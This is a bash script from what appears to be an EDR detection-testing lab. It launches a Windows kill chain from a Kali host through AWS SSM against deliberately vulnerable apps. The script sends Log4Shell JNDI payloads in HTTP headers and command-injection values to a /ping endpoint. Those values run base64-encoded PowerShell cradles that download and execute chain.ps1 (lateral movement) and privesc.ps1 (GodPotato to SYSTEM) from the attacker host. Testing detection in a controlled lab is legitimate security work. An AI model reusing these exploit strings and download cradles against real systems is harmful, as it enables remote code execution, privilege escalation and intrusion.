#!/usr/bin/env bash
# =============================================================================
# detonate.sh — fire the full 3-leg Windows EDR kill chain from Kali.
# =============================================================================
# All legs are driven FROM Kali via SSM (ssmrun.sh), against the vulnerable
# apps on box1, so Cortex causality roots at the exploited process
# (python.exe / java.exe) — NOT at the SSM agent.
#
#   Leg C  Log4Shell (CVE-2021-44228)  -> box1:9090, JNDI callback to rogue-jndi
#   Leg A  command injection :8080     -> pulls + runs chain.ps1  (P0-P8, incl. lateral to box2)
#   Leg B  command injection :8080     -> pulls + runs privesc.ps1 (SeImpersonate -> SYSTEM)
#
# The web response for Legs A/B hangs (HTTP 000) because the backgrounded
# PowerShell inherits the app socket — EXPECTED, the payload still runs.
# Confirm via on-box artifacts (see README "Verify") not the curl exit code.
#
# PREREQ:  aws sso login ; ./preflight.sh all green (esp. LabStmtApi listening on 9090).
# USAGE:   ./detonate.sh
#
# SANDBOX / DEMO ONLY. Run only against the lab you control.
# =============================================================================
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck disable=SC1091
source "$HERE/env.txt"
SSM="$HERE/ssmrun.sh"

echo "DETONATION_START_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)  (use for Cortex creation_time window)"

# Build the Kali-side detonation script. NB: base64 -w0 works on Kali (GNU);
# only macOS base64 lacks it. -EncodedCommand needs UTF-16LE.
cat > /tmp/wedr_detonate.sh <<EOF
set -x
KALI=$KALI_IP
BOX1=$BOX1_IP

echo '########## LEG C: Log4Shell (JNDI -> rogue-jndi) ##########'
for i in 1 2 3; do
  curl -s -o /dev/null -w "log4shell try\$i => %{http_code}\n" --max-time 8 \\
    -H "User-Agent: \\\${jndi:ldap://\$KALI:1389/o=reference}" \\
    -H "X-Api-Version: \\\${jndi:ldap://\$KALI:1389/o=reference}" \\
    "http://\$BOX1:9090/" || echo "curl exit (expected if RCE backgrounds)"
  sleep 3
done

echo '########## LEG A: command-injection -> chain.ps1 (P0-P8 incl lateral) ##########'
CRADLE_A="IEX (New-Object Net.WebClient).DownloadString('http://\$KALI/chain.ps1')"
B64A=\$(printf '%s' "\$CRADLE_A" | iconv -t UTF-16LE | base64 -w0)
PAYLOAD_A="127.0.0.1 & start \"\" /b powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand \$B64A"
curl -s --max-time 8 --get --data-urlencode "host=\$PAYLOAD_A" "http://\$BOX1:8080/ping" \\
  -o /dev/null -w "chain injection => %{http_code} (000/timeout EXPECTED)\n" || echo "curl exit (expected)"

echo 'waiting 75s for chain.ps1 (P0-P8, incl WMI lateral) to work through...'
sleep 75

echo '########## LEG B: command-injection -> privesc.ps1 (GodPotato SeImpersonate->SYSTEM) ##########'
CRADLE_B="IEX (New-Object Net.WebClient).DownloadString('http://\$KALI/privesc.ps1')"
B64B=\$(printf '%s' "\$CRADLE_B" | iconv -t UTF-16LE | base64 -w0)
PAYLOAD_B="127.0.0.1 & start \"\" /b powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand \$B64B"
curl -s --max-time 8 --get --data-urlencode "host=\$PAYLOAD_B" "http://\$BOX1:8080/ping" \\
  -o /dev/null -w "privesc injection => %{http_code} (EXPECTED 200 or 000)\n" || echo "curl exit (expected)"
EOF

"$SSM" "$KALI_ID" AWS-RunShellScript /tmp/wedr_detonate.sh

echo
echo "Detonation fired. Wait ~5 min, then query Cortex for the new case(s):"
echo "  see README 'Verify' (query_cortex.py, tight absolute creation_time window)."
